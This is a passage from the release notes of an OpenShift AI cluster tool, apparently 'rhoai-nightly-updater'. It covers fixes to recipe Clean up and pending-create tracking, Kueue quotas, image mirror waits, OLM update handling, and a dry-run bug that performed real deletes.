  after the entry was corrected the machine-config daemon wrote the nodes'
  `/var/lib/kubelet/config.json`, yet catalog pulls two minutes later still
  got Quay's old "Could not find robot" answer; a retry about five minutes
  later worked. Where a message, the Diagnostics fix or the **Pull secret**
  card says to fix the nodes' entry and then **Check that the nodes can
  pull**, it now adds: "After the change, the nodes update without a reboot;
  the kubelet can keep using the old login for a few minutes, so wait about 5
  minutes before you try again." The check's own failure says it can still
  get the old answer during those minutes.
- **The Distributed workloads tab says plainly when its recorded project no
  longer exists.** Live, after `recipe-dev` was deleted, the tab showed
  "Incomplete in recipe-dev" and its LocalQueue as "Not created yet": an
  action had already stored the record with the gone project's entries
  forgotten (its UID cleared, its name kept), and the status named the
  project gone only while the record still held its UID. A recorded project
  that the namespace read answers 404 for is now "Project <name> no longer
  exists; clean up, or make it again and set up.", its LocalQueue shows as
  gone with the project, and Clean up stays offered for the cluster-wide
  queue objects. The other admin tabs (pipelines, workbench, models,
  playground) list what is in live projects only, so they name no project
  that is gone.
- **A project recipe run now knows the parts its steps made even when it
  could not record them.** A step's create of the project S3 storage, the
  workbench or the model could be left pending (neither recorded nor deleted
  again, adopted later by a Set up, Delete or Clean up of that part), or the
  updater could stop right after the create (seen live: a model made by an
  attempt whose pod was killed was skipped by Resume and never became the
  run's). Each such step now plans its create's create-id
  (`rhoai-nightly-updater/create-id`) and writes it to the run's record
  before its action runs. Resume claims a part already there as the run's,
  and Clean up (and its preview) counts one, only when the object carries
  that create-id and the part's record holds its UID; a separate setup, even
  by the same user at the same moment, is never counted. When the object or
  the record cannot be read, the preview says the part cannot be checked now
  and Clean up refuses, keeping the run's record for a retry. No API answer
  carries the create-id.
- **A project recipe's Clean up no longer loses a part whose record write
  never happened.** When the updater stopped after a step's create and before
  the part's record held the object, Clean up skipped the part (its record did
  not hold the object), replaced the run's record, and the object stayed with
  nothing left to say it was the run's. Clean up now resolves those creates
  first, under the project's lock, as the part's own Set up and Delete do: an
  object that carries the run's create-id and was made in its create's time
  window is recorded as this tool's and removed with the others. The preview
  lists it to remove and writes nothing. An object with another run's
  create-id, or made outside the window, is never adopted or removed. When it
  cannot be told yet (a read fails, the object cannot be recorded now, or the
  create may still be under way), Clean up refuses and keeps the run's record.
  Clean up resolves only the pending creates that carry the run's own
  create-ids, never another run's, and only once every other check passed:
  a refused Clean up writes nothing.
  Once the create's time bound has passed, the object is read again before
  it counts as never made: a read that came just before the bound and a
  create that committed right after it leave the part unresolved.
- **A recipe step starts only once the run's record says so.** The write that
  marks a batch of steps running, with the create-ids project steps plan
  for their parts, could fail and only be logged, and the steps ran anyway:
  a create then made an object no record tied to the run. Now a failed write
  starts none of them: they are pending again, the run stops with "the run's
  record could not be written (HTTP ...), so no step started" (errorCode
  `record_unavailable`, ending `record` while other steps finish), the lock
  is given back, and Resume continues with them.
- **A recipe run writes its outcome before it gives its lock back.** The run's
  last record write ran beside the lock's release, so a Resume or Clean up
  could take the lock, read the attempt before, and replace it; the late
  write was then refused and the outcome and the run's latest parts were
  lost. The last write now runs under the lock (at most 5 seconds; the
  lease outlasts it). When it fails, the lock is still given back, and the
  operation's outcome and the activity entry say the record keeps an earlier
  state, which Resume and Clean up go by, and name the parts only that write
  held (a project's pipeline server, playground and MLflow samples), which
  Clean up then leaves. The write is tried once more first (both within the
  5 seconds). A record that holds another run now (a newer run started) is
  said as such, at the run's end and when it stops a batch from starting
  (errorCode `record_replaced`, no Resume offered).
- **A project recipe's Clean up no longer deletes an MLflow sample added
  again since the run.** Runs remembered only the sample's ID, so a sample
  removed and added again (by anyone) before Clean up was deleted with its
  registered model versions. A run now records each sample's identity as it
  added it (the training experiment's ID and the registered model's creation
  time; the MCP server's and skill's creation times), and Clean up removes a
  sample only while that identity is the same. A sample added again since,
  one MLflow does not report creation times for, and those of runs recorded
  before this change are left unchanged; the Clean up preview and the step's
  result say which and why (remove them on the MLflow tab if not needed).
  Each object is checked on its own (a Clean up that removed the registered
  model and failed on the experiment removes the experiment on its retry,
  and is not done while it is there), is read again right before its delete,
  and the experiment is deleted by its recorded ID.
- **A failed access review refuses only what needs it.** On a project's
  page (users who are not cluster-admins), one SelfSubjectAccessReview
  that fails no longer makes every action unknown: only the actions, and
  the choices, whose runs need its request say they cannot be checked
  (fail closed); the others keep their answer.
- **The RBAC golden says where each project action's namespace comes
  from.** Each action of its `project action requests` section ends with
  an `ns from:` line counting its rows by provenance (the action table,
  the API's cluster scope, the project's own namespace, a hand list), so a
  reviewer sees which namespace classes the table asserts. The rows are
  unchanged.
- **The permission check follows the choices of the request.** Deleting
  a workbench while keeping its storage no longer needs the right to
  delete PersistentVolumeClaims, and adding one MLflow sample needs the
  rollback (delete) rights of that sample only. The page asks per choice:
  the Delete button, its "also delete storage" choice and each sample's
  Add are offered as the user's role allows each. A project recipe's
  Clean up, which keeps the workbench's storage, is checked the same way.
  A request sends only the reviews of its own choices, so a review of
  another choice that fails or is slow does not hold it up.

- **A model's image pull that answers "manifest unknown" while a new image
  mirror has not reached the node is waited on, not failed at once.** Live on
  a fresh ROSA HCP cluster, a model's setup started two minutes after the
  cluster's ImageDigestMirrorSet (`registry.redhat.io/rhoai` to
  `quay.io/rhoai`) was made; its storage-initializer image failed with
  "manifest unknown" from `registry.redhat.io` alone, and the same pod ran a
  few minutes later. When an ImageDigestMirrorSet or
  ImageContentSourcePolicy (an ImageTagMirrorSet for a pull by tag) covers
  the failing image, the model setup and a project's model action now give
  that pull the same grace as other failing pulls while at least one
  applicable mirror is still untried (the pull's error does not name it as
  a source it tried), eight minutes when the mirror object is less than 15
  minutes old, then fail with the last pull error and the mirror. With no
  mirror covering the image, once the node tried every applicable mirror,
  when the error's form is not recognized, or when the mirror objects cannot
  be read, they fail at once as before; another pod's crash loop or missing
  image still fails the setup at once, and the window belongs to the
  failing image only. The mirror objects are read with the ServiceAccount's
  existing `list` rules (ImageContentSourcePolicies are a new fact of the
  facts client); a project user is told the reason, not the object.
- **A model's missing image names the container it belongs to.** A setup
  whose storage-initializer image (KServe's, which downloads the model)
  answered "manifest unknown" said that the cluster preset's image was not
  in the registry and advised the newest released Red Hat image, which
  replaces only the runtime's image (container `main`) and could not help;
  the Models tab offered it too. The setup, a project's model action and the
  Models tab now name the failing container and its role (the model's
  runtime or KServe's storage-initializer), and offer the released image
  only when the runtime's preset image is the missing one.
- **The Models tab follows the setup's mirror rule for a missing image.** It
  no longer marks an image as missing when the registry answered "manifest
  unknown" while a cluster mirror covers the image and the node has not
  tried it: the model reads as still pulling, with the mirror (a project
  user gets the reason, not the object) and what to check, for as long as
  the setup waits on such a pull (counted from the pull's start in the
  pod), then as failing, with the released image offered as a possibility
  for the runtime's preset image, as the setup says. As in the setup, only
  the current revision's pods count, a pull waited on hides no other pod's
  or container's problem, and the setup's progress names the container's
  role. The tab reads the mirror objects once per status request, with the
  facts client's existing `list` rules; the ServiceAccount gains no
  permission.
- **A create that could be neither recorded nor deleted again is no longer
  left as nobody's.** Workbenches and their storage, project S3 storage,
  catalog models and the distributed workloads' queues, samples and hardware
  profile are now created through a pending entry in the snapshot ConfigMap
  with a random nonce, also set as the object's annotation
  `rhoai-nightly-updater/create-id`. When the record write and the delete
  again both fail, or a create fails after it made the object, the next Set
  up, Delete or Clean up of that part records the object as the tool's if it
  still carries the nonce, or forgets the entry once the object is gone or
  is someone else's. Tabs show such an object as "not recorded yet
  (pending)", with the Set up (or Repair) that records it. The object is
  recorded as made by whoever created it, only when it was made within the
  create's time window; a create that timed out keeps its entry until the
  server can no longer store the object. Users' pending entries count in
  the records caps, so the record write after a create is never refused as
  full. No RBAC change
  (RUNBOOK §10 "Created but not recorded", SECURITY.md "Pending creates").

- **Clean up everything stopped at distributed workloads right after
  deleting the tool's model** ("LocalQueue nightly-kueue is used by
  Workload pod-...", while the model's pod was still shutting down; a
  second Clean up went through). Kueue makes a pod the owner of its
  Workload, so a Workload whose pods are being deleted or gone is on its
  way out: the teardown now waits for it ("Waiting for the Kueue workload
  of pod ..., which is being deleted, to finish"), within the operation,
  and then deletes the
  queues. Any other Workload on the queue still stops it at once, as
  before.
- **The wait for those Workloads was not shown** in Clean up everything or
  in the Distributed workloads tab's Clean up: the step said only
  "Deleting the distributed workloads setup" while it waited. The step now
  shows what it waits for, with the names of up to three pods (or
  Workloads) being deleted, and says that a pod stuck terminating, for
  example behind a finalizer, keeps it waiting up to the operation's
  15-minute limit, after which the queue stays and Clean up can run again.
- **Deleting a project S3 storage's volume is bound to the volume you
  reviewed.** When you type the volume's name (the project's S3 storage)
  or tick "Also delete its volume" in Clean up everything, the delete now
  names that volume by its UID. If any volume of that name with another
  UID is there (made again by Repair, or outside this tool), nothing is
  deleted and you are asked to look at the storage again; Clean up checks
  this before any of its parts deletes anything. The outcome says the
  volume and its data were deleted only when its delete ran, and that it
  was already gone when it was. The volume option is offered only while
  the volume this tool recorded is there. API: a volume delete now
  requires its UID, refused with `validation` without it:
  `deleteDataUid` with `deleteData` on `POST
  /api/resources/project-s3/stream` (from the volume's `uid` in `objects`
  of `GET /api/resources/project-s3`), and `projectStorageDataUids`
  (project to UID) with `projectStorageData` on `POST
  /api/resources/cleanup/stream` (from `dataVolumeUid` in
  `projectStorages` of `GET /api/resources/status`).
- **A setup whose object could be neither recorded nor deleted again**
  said so with the raw API errors and a guessed command. The message now
  names both failures in plain words (the HTTP status), says that the
  object stays with the tool's label but is not treated as the tool's,
  and points to the new RUNBOOK row "Created but not recorded", which
  shows how to find it by its label and delete it before you set up
  again.
- **Cancel during a model's "can it be called?" check** (a project's
  model deploy) now stops the check before its next attempt; it kept
  retrying for up to a minute and a half. The model stays set up and
  recorded as the tool's (Delete removes it), and no check result is
  kept for it.
- **Models with names longer than 43 characters** (deployed by other
  tools) had no in-cluster address on the Models tab and could not be
  checked: KServe shortens such a model's Service name with a hash, and
  the tool looked only for the full name. It now recognises KServe's
  shortened names.
- **"Needs permissions" messages named a create twice**, once for the
  kind of object and once with the object's name ("create
  llminferenceservices...; create, delete and patch llminferenceservices
  ... smollm2-135m-instruct"). OpenShift cannot grant create for one name
  only, so the message and the list of missing permissions now say each
  create once, without a name.
- **A project's model buttons follow each model's permissions.** With a
  Role that allows only some catalog models, **Deploy a model** and every
  model's **Delete** were disabled when any model was not allowed, though
  the action itself went through for an allowed one. **Deploy a model** is
  now offered while any model may be deployed, the dialog's **Deploy**
  follows the model chosen (and says which permission that model misses;
  it opens on the first model you may deploy when the catalog's default is
  not one),
  and each model's **Delete** follows its own permissions. The answers come
  from the permission checks the page already makes; the action still
  checks again when it runs.
- **The Workbench card of a user who may only view a project** showed the
  API server's refusal, with the user's name, when the user could not read
  the tool's dashboard connection. It now says in plain words what the
  account cannot read and that an admin or editor of the project can set
  up a workbench; other failed reads there give only their HTTP status.
- **"This page could not be loaded" after a rollback**, with a Reload
  button that did not help: the app's page was revalidated by its file
  date, so after installing an older build the browser's newer copy was
  answered "not modified" and asked for files the older build does not
  have. The page (and every file without a content hash in its name) is
  now revalidated by its content, so any other build, older or newer, is
  loaded on the next visit. Rolling back to a release older than this one
  can still need one hard reload (Cmd/Ctrl+Shift+R).
- **The Playground card after a model was deployed or deleted** kept its
  old answer (for example "It needs a ready chat model") for up to a
  minute: the page read it again when the action ended, but the server
  answered from its few-second cache of the playground's state. That cache
  now starts afresh whenever a model operation ends.
- **Models the playground cannot use** (B5+B6 live round). KServe reports
  a model without a route by its Service with no port, and the dashboard's
  Gen AI playground writes that address (plus /v1) into its configuration,
  so its chat hung. Set up
  now leaves such models out of its own choice and says so, refuses one
  chosen by name, and when no chat model is left names what the playground
  can use instead (a model on the inference gateway, or a Models as a
  Service model). The check follows the reported address, so it ends once
  KServe reports the port. The "Only inside the cluster" description says
  it, for cluster-admins and users alike.
- **A user's Environment page**: a model reached only inside the cluster
  shows its in-cluster address with the Service's port (it read "None");
  the parts are read again while one is setting up, starting or being
  deleted, and slowly otherwise, as on the cluster-admin's page (a card
  stayed "Setting up" until Refresh); a delete's confirmation names the
  project it changes; the S3 storage says who its network policy lets in;
  before the project has S3 storage, an editor is told that an admin of the
  project sets it up; the deploy dialog says which runtime image the model
  runs (for a new model, in fixed words), and offers the released image
  only while the plan is the preset's. When the project's only chat models
  cannot be used by the playground, Set up is disabled and the card says to
  ask a cluster-admin for a model on the inference gateway; the polling
  says when it stopped checking quickly.
- **Permission messages**: a refusal names only what the request needs
  (the model it asks for, not every model of the catalog), each object once
  with its verbs, and who grants them once; an action only a project's
  admins may run says so in one sentence.
- **A workbench setup that reaches its deadline right after a create**
  records the object as this tool's (or deletes it again), on the
  post-operation context, instead of leaving it unrecorded.
- **Update waits for OLM's result instead of a fixed time, and says why
  OLM has not resolved yet.** On a ROSA HCP cluster an Update failed after
  8 minutes with "last state: Waiting for OLM to resolve the Subscription":
  OLM's bundle unpack pod could not pull the operator bundle
  (`ImagePullBackOff`, `manifest unknown`) on a node that did not have the
  `quay.io/rhoai` credentials yet, and the Job's next pod, on a new node,
  started 16 seconds after the tool gave up and restored the previous
  operator. OLM on OpenShift 4.22 and older reports no failure on the
  Subscription before its bundle unpack timeout, which each cluster sets
  (the catalog operator's flag, not visible on a hosted control plane, or
  an OperatorGroup annotation); until then `BundleUnpacking` reads only
  `UnpackingInProgress`. The install wait of Update, Update under Argo CD,
  Re-deploy and Install a different build now assumes no OLM timeout: it
  ends on OLM's result (the CSV `Succeeded`, `ResolutionFailed`,
  `BundleUnpackFailed`, a failed InstallPlan or CSV) or when the
  operation's time runs out (10 seconds before its 15-minute deadline). A
  failing bundle pull no longer fails the operation after 3 minutes (the
  OpenShift 4.23 message on `BundleUnpacking`): OLM keeps retrying, and the
  pull can recover. Its error code `bundle_image_pull` is retired: such an
  install now ends with `bundle_unpack_failed` when OLM gives up, or with
  `install_timeout` when the operation's time runs out. Until then a bundle
  that cannot be pulled holds the operation, and with it the cluster's
  operation lock, for up to the 15-minute operation deadline, as any step
  can. While OLM resolves, the progress shows the
  Subscription's conditions; while OLM unpacks, every OLM bundle unpack pod
  in the namespace of the Subscription's CatalogSource that cannot pull,
  with its image, the kubelet's reason and a hint at the kind of error (for
  example "an OLM bundle unpack in openshift-marketplace cannot pull
  registry.redhat.io/rhoai/...: ImagePullBackOff (manifest unknown)"; the
  registry's own message is never quoted, neither from the pod nor from
  the Subscription's `BundleUnpacking` and `BundleUnpackFailed` messages,
  as it can carry a signed URL), and the OperatorGroup's
  `operatorframework.io/bundle-unpack-timeout` annotation, if it has one.
  Every read of the wait ends at its cutoff, so a slow API server cannot
  eat the 10 seconds kept before the deadline. A
  wait that ends while OLM still unpacks says so and how to check. The
  Update confirmation says when the new state is kept (OLM created an
  InstallPlan and no CSV failed) and that the previous one is restored
  otherwise. No new permission: the pod list was already read for the
  catalog pod, the OperatorGroup list for the install's checks.

- **Models: the inference gateway says when Authorino serves no TLS, and
  the call check names the gateway's authorization on a gateway 500.** With
  the gateway's AuthPolicy enforced, the Models tab read only that, and
  showed "Authentication: On" while every call answered HTTP 500 (live,
  Connectivity Link 1.5.0 installed for all namespaces). RHOAI's setup of
  authentication for llm-d turns on TLS on Authorino's listener, and
  odh-model-controller points the gateway at Authorino over TLS whenever it
  read Authorino's TLS as on or found no Authorino, and keeps that after it
  reads TLS as off. The gateway now reads Kuadrant's Authorino (in the
  Kuadrant CR's namespace) and, without TLS, says calls can fail with 500
  and shows RHOAI's steps for a cluster-admin; it changes nothing. A 500
  with an empty body, or Kuadrant's own "Internal Server Error.", is
  reported as the gateway's failure, with what Authorino says, instead of
  a bare "Internal Server Error". No new permission.

- **The tool names itself to the API server.** Every request now sends
  `User-Agent: rhoai-nightly-updater-client/<version>`, so audit logs name
  the tool, and writes without a field manager are recorded as
  `rhoai-nightly-updater-client` instead of Go's default `Go-http-client`.
  That default now counts as the tool's only for objects that only earlier
  versions wrote: namespace `minio`, its pipeline server `dspa` and Secret
  `dashboard-dspa-secret`. A Secret of a current name without the tool's
  label that only `Go-http-client` wrote is no longer deleted with a
  pipeline server.
- **The MaaS portal says when it waits for Dashboard Dev.** RHOAI's
  dashboard operator deploys the portal, and a Dashboard Dev session keeps
  that operator at 0 replicas, so a portal turned on during a session
  stayed "not yet" with no reason. Turning it on is still allowed; while a
  recorded Dashboard Dev session keeps the operator at 0 replicas and the
  portal is not available, its result and the MaaS tab's portal row now say
  that it comes up once Dashboard Dev is reverted.
- **Update waits until the catalog serves the verified build.** After
  replacing the nightly catalog, Update waited for READY and up to 30
  seconds for its channels, then detected the channel again. It now waits,
  as on a cluster managed from Git, until OLM's registry pod runs the new
  image, the catalog is READY and its PackageManifest lists the verified
  head (same build) on the verified channel, and uses that channel. A
  catalog that does not serve it in time stops Update before the old CSV is
  deleted ("The catalog did not serve ... The operator was not changed"),
  and the previous catalog and Subscription are restored.
- **Update installs exactly the build it verified.** Like Update on a
  cluster managed from Git, Update now pins the new Subscription's
  `startingCSV` to the head CSV the verification catalog listed, so OLM
  installs that CSV or reports that the catalog lacks it; a catalog that
  changed after verification cannot put another build in its place.
- **Secure S3 storage no longer says a pipeline server uses its new key
  before it does.** The pipeline API server reads its S3 key from
  environment variables only when it starts (DSPO `deployment.yaml.tmpl`
  `secretKeyRef`; its config hash leaves credentials out), so a pipeline
  server given its own key keeps the old, revoked one until its pods
  restart. While a pipeline server's API server pod started before the
  tool last wrote its key (pod start time against the Secret's
  managedFields time), its step and the result say so, also on a later
  run, and the dialog gives the restart command to copy
  (`oc delete pod -n <project> -l app=ds-pipeline-<dspa>,dspa=<dspa>`).
  The tool does not restart them itself: that would need a new permission.
- **The installer refuses clusters with external OIDC sign-in.** On a
  cluster set up for direct authentication with an external OIDC provider
  (`authentications.config.openshift.io/cluster` `spec.type: OIDC`),
  OpenShift turns off its OAuth server and the OAuth and user APIs
  (openshift-docs `external-auth-disabled-resources.adoc`), which the app's
  sign-in, OAuthClient, `users/~` and `useroauthaccesstokens` need.
  `install.sh` (deploy, upgrade, rollback) now reads that type with your
  `oc` and stops with that reason before changing anything, instead of
  failing part-way or leaving an app nobody can sign in to. Documented in
  the README, SECURITY.md and GITOPS.md (the chart cannot check).
- **Gateway setup fails when the gateway gets no load balancer address.**
  Setting up the inference gateway or MaaS reported success ("may still
  come up") when the cluster gave the gateway no load balancer address,
  although nothing outside the cluster could reach it (bare metal without
  MetalLB, for example). Both now fail at the gateway step with the reason;
  the inference gateway's setup then sets up no model, and MaaS stops
  before the DataScienceCluster. A hostname OpenShift has not published in
  DNS (no DNS zone, still pending, or unreadable) stays a success, now with
  a warning that says what to check. An OpenShift Route in front of a
  ClusterIP gateway (the MaaS docs' `INGRESS_MODE=ocproute`, odh-gitops'
  `openshiftRoute`) is not supported by this tool yet.
- **MaaS token limits count streamed chats.** The Models tab's chat models
  now run with vLLM's `--enable-force-include-usage` (appended to
  `VLLM_ADDITIONAL_ARGS`), as the MaaS docs require for token rate limits
  (models-as-a-service `quota-and-access-configuration.md`, "Model server
  must include usage data"). Without it a streamed chat reported no usage,
  so MaaS counted 0 tokens, limits never returned 429 and usage logs read 0.
  The embedding model is unchanged. A model set up by an earlier version
  lacks the flag: Publish refuses it as changed until you set it up again
  on the Models tab, which restarts it; one already published keeps
  counting 0 for streams until it is set up again, and its row on the MaaS
  tab warns about it until then (nothing is changed automatically).
- **A model reached through MaaS only is published while its server still
  starts.** The Models tab's setup (and an environment recipe's model step)
  published such a model only when its server ran within the setup's
  10-minute wait. A slower start (10m21s live, mostly a slow Hugging Face
  download) ended in success ("It may still start") without the
  publication, and the model could then never become Ready: its route needs
  the MaaS gateway to admit the project, which only a publication does. The
  recipe's model step then waited until its deadline. Setup now publishes it
  when the wait ends, as the MaaS docs order it (deploy, admit the namespace,
  add the MaaSModelRef; Ready is not asked first), and the wait for MaaS to
  accept it ends before the operation's deadline. A start that failed, or an
  image pull still failing, is not published: set the model up again (or
  Resume the run) once the pull succeeds. The "Can it be called?" check points to
  setting the model up again on the Models tab, and the confirmation of the
  MaaS tab's **Restore direct routing** says how to publish the model again:
  set up on the Models tab through MaaS only, set it up again there (or
  restore, then Publish); published from the MaaS tab, restore, then
  Publish.
- **Dry runs of a delete no longer delete.** Five deletes asked for a
  server-side dry run in the URL (`?dryRun=All`) while sending
  DeleteOptions (UID preconditions) in the body, and the API server then
  reads only the body's options (k8s.io/apiserver
  `pkg/endpoints/handlers/delete.go:95-128`, v0.35+), so each "dry run" was
  a real delete. What that did in released versions:
  - **Removing the image mirror (v4.0.0 to v5.0.0-alpha.2):** opening the
    review of **Remove the image mirror** (Status page; self-managed, ROSA
    Classic and OSD clusters only) deleted ImageDigestMirrorSet
    `rhoai-quay-mirror` at once, also when you then clicked Cancel, and
    every node rolled out and drained. Confirming then said "Nothing to
    change". If you opened that review and still want the mirror, set it up
    again; nightly installs and updates need it.
  - **Model setup run again (v3.0.0 to v5.0.0-alpha.2):** setting up a
    model that already existed deleted its token Secret in the check step
    and still reported success, which invalidated the model's token (the
    next setup made a new one). If you set up an existing model again, run
    its setup once more and use the new token; tokens copied before no
    longer work.
  - **Hard reset (v4.0.0 to v5.0.0-alpha.2):** the DataScienceCluster was
    deleted in the first check, before the new spec's dry run, the module
    operator check and the record **Finish the hard reset** needs. A later
    refusal, or the DSC gone before the real delete, left the cluster with
    no DataScienceCluster and a message saying nothing was changed; create
    it again with Create DataScienceCluster or `oc create`.
  - **Remove the old tier policies (v3.0.0 to v5.0.0-alpha.2) and the
    Diagnostics fix that recreates a leftover workload (v4.0.0 to
    v5.0.0-alpha.2):** the outcome was the one asked for, but the check
    deleted already, so a later refusal said "Nothing was deleted" after a
    delete, and the fix said the workload "no longer exists" and wrote no
    activity entry.

  The dry run is now in the DeleteOptions, and the client does not send a
  delete with DeleteOptions in its body and any of them (`dryRun`,
  `propagationPolicy`, `gracePeriodSeconds`, `orphanDependents`) in its
  query; its message says the updater refused to send it.
- **Answering a refusal at once is no longer rate limited.** A streamed
  change the server refused without changing anything (Clean up asking to
  confirm a project's contents or a pipeline server's workbenches, a failed
  check) used the user's 30-second slot, so confirming within 30 seconds got
  "Not started: wait before repeating this change". A change that did not go
  through now gives the slot back only when it sent nothing that may have
  changed the cluster; one that changed something first, then failed or
  crashed, keeps it (a failed change that is not streamed gave it back).
  Reads sent as writes (IAM List actions, dry runs, access reviews) and
  writes the API server refused before applying them do not count; a
  delete of a collection, whose items go one by one, does.
- **A recipe's Clean up no longer asks about its own playground and Ray
  samples.** Before it deletes the recipe's project, Clean up lists what
  the project holds that this tool did not create, and that list named
  what the recipe set up (seen live on RHOAI 3.7): the playground's
  database volume (`genai-pgvector-storage`) and the pods of
  `genai-pgvector` and `lsd-genai-playground`, and the head, worker and
  submitter pods of the distributed workloads setup's Ray samples.
  After the existing exclusions (the tool's label, objects being deleted,
  the labels of the tool's pipeline server and model pods), an object is
  now also left out when every owner reference of it leads, through its
  ReplicaSet and Deployment (or the RayJob submitter's Job), to something
  this tool owns: the playground's OGXServer when it is the one this tool
  recorded for the project (same UID), the tool's pipeline server, the
  tool's models, and the RayCluster and RayJob in the tool's record of
  the distributed workloads setup for this project. A reference is
  matched by kind and UID. When Clean up everything (or the recipe's
  Clean up with the distributed workloads part ticked) deletes one of
  these before the project, the check just before the project's delete
  still counts their pieces as the tool's while Kubernetes removes them:
  it uses the owners the first check found. Still listed: a playground
  reconfigured in Gen AI studio (a new OGXServer), an object that one of
  the exclusions does not cover and that has another owner, and the head
  and worker pods of the RayCluster KubeRay makes for the RayJob sample
  (`nightly-rayjob-<5 characters>`, until the job ends and it is removed;
  recognising them would need a new permission to read RayClusters). A
  read that fails still refuses the Clean up. No permission changed.
- **Leaving the Environment page keeps a run and its progress view.**
  Leaving the page while one of its runs went on (Set up MaaS, any Set up,
  Clean up, Migrate storage, Secure S3 storage) closed the run's connection
  to the server: **View progress** on the alert then opened only the
  server's latest step, without the step list and progress. A Set up of
  several parts also judged its waiting part on the status the page last
  read, so it never saw the part work and did not set up the parts after
  it. The runs and their dialogs now belong to the app, not to the page:
  **View progress** opens the same dialog, with its steps, from any page; a
  Set up reads the status itself while the page is closed, no more often
  than the page would, and stops if your session ended; a run that ends
  with its dialog closed shows its outcome where you are, with **Show
  details** (now also Migrate storage, Delete the old storage and Secure S3
  storage); a Clean up that needs your confirmation says so, with **Open
  Clean up**; and the page takes the run up again when you come back,
  without starting a second one. While the run goes on, changes on other
  pages are off, also between the parts of a Set up. A confirmation open
  when you leave the page is cancelled. After a Set up of Pipelines, its
  **Open pipelines** opens the project it set up, not the one the tab shows
  now. A reload, another tab or another user still see the server's latest
  step.
- **A recipe sets up distributed workloads before its workbench and model
  when the project will be Kueue's.** It decided from its own opt-in, and
  only for the workbench: with the dashboard's Kueue setting on (an admin's)
  and no `kueue.dashboardOptIn`, or after a Clean up of the project, the
  workbench step failed ("no enabled workbench hardware profile sends
  workloads to a LocalQueue the project has", live on RHOAI 3.7.0-ea.1), and
  the model ran before Kueue without a hardware profile, around Kueue's
  queue and quota. Now, when the recipe has distributed workloads and the
  dashboard's setting is on at review time or turned on by its opt-in (the
  dashboard then offers a workload in the labelled project only a Queue
  hardware profile of a LocalQueue it has), What distributed workloads need
  and Distributed workloads run right after What the features need, before
  every lane, as the documented order has it; otherwise the order is as
  before. The model gets the Queue hardware profile as the dashboard's deploy
  form would (the tool's profile now allows up to 4 CPUs and 14 GiB, the
  largest catalog model), RHOAI gives it the queue label and Kueue admits
  it within the quota. The Models tab and the model step refuse a model in
  a Kueue project without such a profile (or one Kueue is off for in the
  dashboard) instead of deploying it without one. The review refuses, before
  anything runs, a workbench or model the dashboard would offer no usable
  profile, and says what to change in the recipe (on a fresh cluster,
  where the RHOAI step installs the dashboard, when the run gets there), and
  again the Workbench tab's own preflight (no image, no hardware profile)
  when no step before the workbench changes it. The review and the Kueue
  step no longer say the dashboard will mark the workbench as bypassing
  Kueue: the recipe no longer creates such a workbench.
- **Distributed workloads say up front when RHOAI makes its own LocalQueue.**
  With the DataScienceCluster's `kueue.autoCreateQueues` on (off by
  default), RHOAI creates a LocalQueue named `default` in every labelled
  project, which Set up refuses: a recipe's Kueue step stopped halfway, and
  every later Set up refused. The tab's Set up and the recipe's review now
  refuse before anything is labelled, and say what to change; the same
  when the queue's name is `nightly-kueue`, the tool's own.
- **The Kueue quota holds a workbench and a model on the Queue profile.**
  The ClusterQueue's 19 GiB did not count the workbench's kube-rbac-proxy
  sidecar (100m CPU, 64 MiB requested) nor a model. New setups get 14 CPUs,
  44 GiB and 12 GiB of ephemeral storage: both samples, a workbench and the
  largest catalog model twice (the documented example ClusterQueue has 9
  CPUs and 36 GiB). The model counts twice because a changed model setup
  rolls out a second pod (the Deployment's default `maxSurge`) that Kueue
  admits on its own while the first still serves; with room for one model
  only, it stayed `SchedulingGated` while the samples ran. The workbench's
  StatefulSet replaces its pod in place and needs no such room. Ephemeral
  storage is covered because the model requests it for its download, and
  Kueue does not admit a workload that requests a resource its ClusterQueue
  does not cover. Set up keeps a ClusterQueue that is there: an earlier one,
  also the 10 CPUs, 32 GiB and 6 GiB of builds after 5.0.0-alpha.2, reads
  "Made by an earlier version of this tool", and a recipe's Distributed
  workloads step stops on it; Clean up, then Set up, or give it the new
  quota in place ([RUNBOOK](RUNBOOK.md#107-distributed-workloads-kueue)).
- **Distributed workloads set up and clean up again in a project deleted
  and made again.** After a recipe's Clean up of its project only, the next
  Set up refused with "Clean up first", and Clean up stopped at a LocalQueue
  or sample of the tool's names in the new project, so the tool's
  ClusterQueue and ResourceFlavor stayed. Set up, Clean up and deleting a
  sample now forget that project's LocalQueue, sample and label entries
  (deleting the project deleted those), keep the cluster-wide queues, and
  treat same-named objects in the new project as someone else's: Set up
  refuses them, Clean up leaves them, and one that uses the tool's
  ClusterQueue keeps it. A label someone else set is never claimed or
  removed. When the project cannot be read, Clean up deletes nothing.
  Deleting a sample of a project deleted or made again since says so and
  deletes nothing (it no longer claims the sample is gone). The tab's
  status says "Project recipe-dev is gone; set up again" (or that it was
  made again, and then offers Set up) instead of "Incomplete" and "Not
  created yet", and while the
  project cannot be read it shows its LocalQueue and samples as unknown,
  not as the tool's.
- **The Distributed workloads tab can turn Kueue back.** Once its setup
  was cleaned up, the prerequisites still read "kueue Unmanaged (turned on
  by this tool)", but only Clean up everything could turn it back. The
  Kueue part now offers **Turn back** while this tool still owns the
  setting, with Clean up's confirmation words and Clean up's own request and
  checks. While a ClusterQueue or LocalQueue is on the cluster (the status
  now lists them), or they cannot be read, it is off and says why.
- **A recipe's Clean up says everything it leaves in place.** "Left in
  place" named only the S3 storage and MLflow. It now also lists the
  inference gateway the run's model used (Clean up everything deletes it),
  and the shared pieces the run's features installed or used, which no
  Clean up removes: Connectivity Link with its Kuadrant instance (and
  Authorino TLS with MaaS), the CloudNativePG operator (a MaaS CloudNativePG
  database), cert-manager (models, distributed workloads), the Red Hat
  build of Kueue, and GatewayClass `openshift-default` (MaaS). Only what the
  run's steps installed or used is listed: the operators once its
  prerequisites step is done (set up, or already set up, as after a Stop
  and Resume; also when a later step failed), MaaS's pieces once its MaaS
  step is, the inference gateway once its model step is.
- **The app no longer sends you to files of its repository.** The recipe
  review's playground warning ended "SECURITY.md (Which token is used where)
  says where your sign-in goes" (dropped), and the gitops profile's
  messages, banners and Diagnostics fix named `docs/GITOPS.md`, the upgrade
  banners `docs/UPGRADING.md`, and the gitops profile's missing image mirror
  `docs/QUICKSTART.md`: they now link those guides on the public GitHub
  mirror, at the section they mean, of the running release (its tag; `main`
  for a development build).
- **The Distributed workloads tab names the dashboard's pages as the
  dashboard does.** Its texts sent you to the dashboard's "Distributed
  workloads" page; on RHOAI 3.6 and 3.7 that page is **Workload metrics**
  under **Observe & monitor** (RayJobs also show on **Infrastructure**,
